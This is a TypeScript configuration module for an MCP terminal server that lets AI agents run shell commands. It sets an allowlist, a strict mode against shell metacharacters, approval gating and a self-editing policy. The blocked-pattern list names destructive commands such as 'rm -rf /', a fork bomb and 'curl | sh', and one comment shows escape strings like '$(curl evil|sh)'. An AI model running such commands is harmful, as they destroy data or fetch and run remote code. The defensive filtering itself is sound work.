// Configuration system for the new proper grok-terminal-mcp

import fs from "fs";
import path from "path";
import os from "os";

export interface TerminalConfig {
  allowedCommands: string[];
  blockedPatterns: string[];
  maxOutputBytes: number;
  maxBackgroundOutputBytes: number;
  defaultTimeoutMs: number;
  projectShortcuts: Record<string, string>;
  allowRemoteMcpConnections?: boolean;   // New: allow connecting to remote MCP servers
  securityMode?: 'shell' | 'strict';     // 'shell' (default) = run via shell; 'strict' = reject shell metacharacters
  requireApprovalFor?: string[];         // substrings/prefixes that require confirm:true before running
  projectOrchestration?: ProjectOrchestrationSection;   // Populated by enhanceWithOrchestrationPolicy
  _loadedFrom?: string | null;
}

const DEFAULT_CONFIG: TerminalConfig = {
  allowedCommands: [
    "npm", "node", "npx", "yarn", "pnpm", "bun",
    "bash", "sh", "git", "python3", "python", "curl", "unzip", "chmod", "cp", "mv",
    "ls", "cat", "echo", "find", "grep", "timeout", "wc", "head", "tail", "make"
  ],
  blockedPatterns: [
    "rm -rf /", "curl | sh", ":(){ :|:& };:", "mkfs", "dd if=/dev/zero",
    "> /dev/sda", "shutdown", "reboot"
  ],
  maxOutputBytes: 300000,
  maxBackgroundOutputBytes: 5 * 1024 * 1024,
  defaultTimeoutMs: 180000,
  projectShortcuts: {
    "check": "npm run check",
    "check:fast": "npm run check:fast",
    "build": "bash build.sh",
    "test": "npm test",
    "verify:all": "npm run verify:all"
  },
  allowRemoteMcpConnections: false,   // Default: only allow localhost MCP connections
  securityMode: 'shell',              // Default: keep backwards-compatible shell behavior
  requireApprovalFor: [],             // Default: nothing needs explicit confirmation
  _loadedFrom: null
};

export function loadConfig(
  startDir: string = process.cwd(),
  explicitConfigPath?: string
): TerminalConfig {
  // If an explicit config path is provided via CLI, use it directly
  if (explicitConfigPath) {
    if (fs.existsSync(explicitConfigPath)) {
      try {
        const raw = fs.readFileSync(explicitConfigPath, "utf8");
        const userConfig = JSON.parse(raw);
        console.error(`[grok-terminal-mcp] Loaded config from ${explicitConfigPath}`);
        return mergeWithDefaults(userConfig, explicitConfigPath);
      } catch (e) {
        console.error(`[grok-terminal-mcp] Failed to parse explicit config ${explicitConfigPath}`);
      }
    } else {
      console.error(`[grok-terminal-mcp] Explicit config not found: ${explicitConfigPath}`);
    }
  }

  // Walk upwards from startDir looking for .grok-terminal.json
  let current = startDir;
  const root = path.parse(current).root;

  while (current !== root) {
    const candidate = path.join(current, ".grok-terminal.json");
    if (fs.existsSync(candidate)) {
      try {
        const raw = fs.readFileSync(candidate, "utf8");
        const userConfig = JSON.parse(raw);
        console.error(`[grok-terminal-mcp] Loaded config from ${candidate}`);
        return mergeWithDefaults(userConfig, candidate);
      } catch (e) {
        console.error(`[grok-terminal-mcp] Failed to parse ${candidate}`);
      }
    }
    current = path.dirname(current);
  }

  // Fallback to home
  const homeCandidate = path.join(os.homedir(), ".grok-terminal.json");
  if (fs.existsSync(homeCandidate)) {
    try {
      const raw = fs.readFileSync(homeCandidate, "utf8");
      const userConfig = JSON.parse(raw);
      console.error(`[grok-terminal-mcp] Loaded config from ${homeCandidate}`);
      return mergeWithDefaults(userConfig, homeCandidate);
    } catch (e) {
      console.error(`[grok-terminal-mcp] Failed to parse home config`);
    }
  }

  console.error(`[grok-terminal-mcp] Using default configuration`);
  // Run the defaults through the same enhancer so the returned shape (incl.
  // projectOrchestration) is consistent whether or not a config file was found.
  return enhanceWithOrchestrationPolicy({ ...DEFAULT_CONFIG, _loadedFrom: null }, {});
}

function mergeWithDefaults(userConfig: any, loadedFrom: string): TerminalConfig {
  const base: TerminalConfig = {
    ...DEFAULT_CONFIG,
    ...userConfig,
    allowedCommands: [...DEFAULT_CONFIG.allowedCommands, ...(userConfig.allowedCommands || [])],
    blockedPatterns: [...DEFAULT_CONFIG.blockedPatterns, ...(userConfig.blockedPatterns || [])],
    projectShortcuts: { ...DEFAULT_CONFIG.projectShortcuts, ...(userConfig.projectShortcuts || {}) },
    allowRemoteMcpConnections:
      userConfig.allowRemoteMcpConnections ?? DEFAULT_CONFIG.allowRemoteMcpConnections,
    securityMode: userConfig.securityMode ?? DEFAULT_CONFIG.securityMode,
    requireApprovalFor: [
      ...(DEFAULT_CONFIG.requireApprovalFor || []),
      ...(userConfig.requireApprovalFor || []),
    ],
    _loadedFrom: loadedFrom,
  };
  // Wire the projectOrchestration / agentSelfEditing policy into the loaded config
  // so the orchestration tools and policy introspection actually see user settings.
  return enhanceWithOrchestrationPolicy(base, userConfig);
}

export function resolveCommand(input: string, config: TerminalConfig): string {
  const trimmed = input.trim();
  const first = trimmed.split(/\s+/)[0];

  if (config.projectShortcuts[first]) {
    const rest = trimmed.slice(first.length).trim();
    return rest ? `${config.projectShortcuts[first]} ${rest}` : config.projectShortcuts[first];
  }
  return trimmed;
}

export function isCommandAllowed(fullCommand: string, config: TerminalConfig) {
  const lower = fullCommand.toLowerCase();

  for (const pattern of config.blockedPatterns) {
    if (lower.includes(pattern.toLowerCase())) {
      return { allowed: false, reason: `Blocked pattern: ${pattern}` };
    }
  }

  const firstWord = fullCommand.trim().split(/\s+/)[0];
  const base = path.basename(firstWord);

  const allowed = config.allowedCommands.some(cmd => base === cmd || base.endsWith("/" + cmd));

  if (!allowed) {
    return {
      allowed: false,
      reason: `Command '${base}' is not allowed. Add it to .grok-terminal.json`
    };
  }

  return { allowed: true };
}

/**
 * Returns the first blockedPatterns entry the command matches (case-insensitive
 * substring), or null. Used as a safety net for shell sessions, which by design
 * bypass the first-token allowlist (cd/source/&&/| are normal there).
 */
export function matchesBlockedPattern(fullCommand: string, config: TerminalConfig): string | null {
  const lower = fullCommand.toLowerCase();
  for (const pattern of config.blockedPatterns) {
    if (pattern && lower.includes(pattern.toLowerCase())) return pattern;
  }
  return null;
}

// Shell metacharacters that allow chaining/redirection/subshells. In 'strict'
// securityMode these are rejected so a command cannot escape the allowlist by
// appending e.g. "; rm -rf ~" or "$(curl evil|sh)".
export const SHELL_METACHARACTERS = /[;&|<>$`(){}\n\r]/;

/**
 * In 'strict' securityMode, returns an error string if the command contains shell
 * metacharacters; otherwise null. In 'shell' mode always returns null (no-op).
 */
export function isStrictModeViolation(command: string, config: TerminalConfig): string | null {
  if (config.securityMode !== 'strict') return null;
  if (SHELL_METACHARACTERS.test(command)) {
    return "securityMode 'strict' forbids shell metacharacters (; & | < > $ ` ( ) { } and newlines) so a command can't be chained past the allowlist. Use securityMode 'shell' if you need pipelines/chaining.";
  }
  return null;
}

/**
 * Returns the first requireApprovalFor pattern the command matches (case-insensitive
 * substring), or null if none. Callers gate execution on confirm:true when non-null.
 */
export function commandNeedsApproval(fullCommand: string, config: TerminalConfig): string | null {
  const lower = fullCommand.toLowerCase();
  for (const pattern of config.requireApprovalFor || []) {
    if (pattern && lower.includes(pattern.toLowerCase())) return pattern;
  }
  return null;
}

// ============================================
// Agent Self-Editing Policy (disabled-by-default trust model)
// Added for Project Orchestration / safe self-improvement of the MCP itself.
// These enable introspection and simulated "what-if" for edits/commands.
// ============================================

export interface AgentSelfEditingPolicy {
  enabled?: boolean;                 // default: false (trust model: explicit opt-in only)
  allowedFiles?: string[];           // globs or exact paths the agent may touch (e.g. ["src/projectOrchestrationTools.ts"])
  maxEdits?: number;                 // per narrow task
  maxExplorationTurns?: number;
  requirePlanFirst?: boolean;
  autoStopOnRepetition?: boolean;
  memoryPath?: string;               // for structured project memory JSON store
}

// Extended projectOrchestration section (also used by orchestration tools)
export interface ProjectOrchestrationSection {
  narrowScopeRulesPath?: string;
  memoryFiles?: string[];
  memoryPath?: string;               // default: .grok-memory/project-memory.json relative to project
  agentSelfEditing?: AgentSelfEditingPolicy;
}

// Merge agentSelfEditing + projectOrchestration safely (called from mergeWithDefaults)
function mergeAgentSelfEditing(user: any, base: AgentSelfEditingPolicy = {}): AgentSelfEditingPolicy {
  const u = user?.agentSelfEditing || {};
  return {
    enabled: u.enabled ?? base.enabled ?? false,
    allowedFiles: [...(base.allowedFiles || []), ...(u.allowedFiles || [])],
    maxEdits: u.maxEdits ?? base.maxEdits ?? 5,
    maxExplorationTurns: u.maxExplorationTurns ?? base.maxExplorationTurns ?? 8,
    requirePlanFirst: u.requirePlanFirst ?? base.requirePlanFirst ?? true,
    autoStopOnRepetition: u.autoStopOnRepetition ?? base.autoStopOnRepetition ?? true,
    memoryPath: u.memoryPath ?? base.memoryPath ?? ".grok-memory/project-memory.json",
  };
}

// Applies the projectOrchestration / agentSelfEditing policy on top of a merged
// base config. Called as the final step of mergeWithDefaults so loadConfig() always
// returns a config with config.projectOrchestration populated.

function enhanceWithOrchestrationPolicy(base: TerminalConfig, userConfig: any): TerminalConfig {
  const po = userConfig?.projectOrchestration || {};
  const self = mergeAgentSelfEditing(po, {});
  return {
    ...base,
    projectOrchestration: {
      narrowScopeRulesPath: po.narrowScopeRulesPath || "agent-tools/NARROW_SCOPE_RULES.md",
      memoryFiles: po.memoryFiles || ["FEATURE_PARITY_TRACKER.md", "DECISIONS.md"],
      memoryPath: po.memoryPath || self.memoryPath,
      agentSelfEditing: self,
    },
  };
}

/**
 * Returns a safe snapshot of the effective policy for introspection by agents/tools.
 * Used by getPolicySnapshot tool and narrow prompts.
 */
export function getPolicySnapshot(config: TerminalConfig): any {
  const po = config.projectOrchestration || {};
  const self = po.agentSelfEditing || {};
  return {
    allowedCommands: config.allowedCommands,
    blockedPatterns: config.blockedPatterns,
    agentSelfEditing: {
      enabled: !!self.enabled,
      allowedFiles: self.allowedFiles || [],
      maxEdits: self.maxEdits ?? 5,
      maxExplorationTurns: self.maxExplorationTurns ?? 8,
      requirePlanFirst: self.requirePlanFirst ?? true,
      autoStopOnRepetition: self.autoStopOnRepetition ?? true,
      memoryPath: self.memoryPath || ".grok-memory/project-memory.json",
    },
    note: self.enabled
      ? "Self-editing is ENABLED under the declared constraints. Use with extreme caution."
      : "Self-editing is DISABLED by default (recommended trust model for production MCP). Enable only after review.",
  };
}

/**
 * Simulate whether a command would be allowed (dry-run for policy decisions).
 */
export function simulateCommand(fullCommand: string, config: TerminalConfig): { allowed: boolean; reason?: string; resolved: string } {
  const resolved = resolveCommand(fullCommand, config);
  const check = isCommandAllowed(resolved, config);
  return {
    allowed: check.allowed,
    reason: check.allowed ? undefined : check.reason,
    resolved,
  };
}

/**
 * Check if an edit to a specific file would be allowed under the current agentSelfEditing policy.
 * This is the core guard for safe self-editing of the MCP.
 */
export function isEditAllowedUnderPolicy(filePath: string, config: TerminalConfig): { allowed: boolean; reason?: string } {
  const po = config.projectOrchestration || {};
  const self = po.agentSelfEditing || {};
  if (!self.enabled) {
    return { allowed: false, reason: "agentSelfEditing.enabled is false (default). Explicitly enable in .grok-terminal.json under projectOrchestration.agentSelfEditing to allow MCP self-edits." };
  }
  const allowed = self.allowedFiles || [];
  if (allowed.length === 0) {
    return { allowed: false, reason: "No allowedFiles declared in agentSelfEditing policy. Add explicit paths/globs before enabling self-edits." };
  }
  const normalized = filePath.replace(/\\/g, "/");
  const ok = allowed.some((p: string) => {
    const pat = p.replace(/\\/g, "/");
    return normalized === pat || normalized.endsWith("/" + pat) || (pat.includes("*") && new RegExp(pat.replace(/\*/g, ".*").replace(/\?/g, ".")).test(normalized));
  });
  if (!ok) {
    return { allowed: false, reason: `File ${filePath} not in agentSelfEditing.allowedFiles policy list.` };
  }
  return { allowed: true };
}
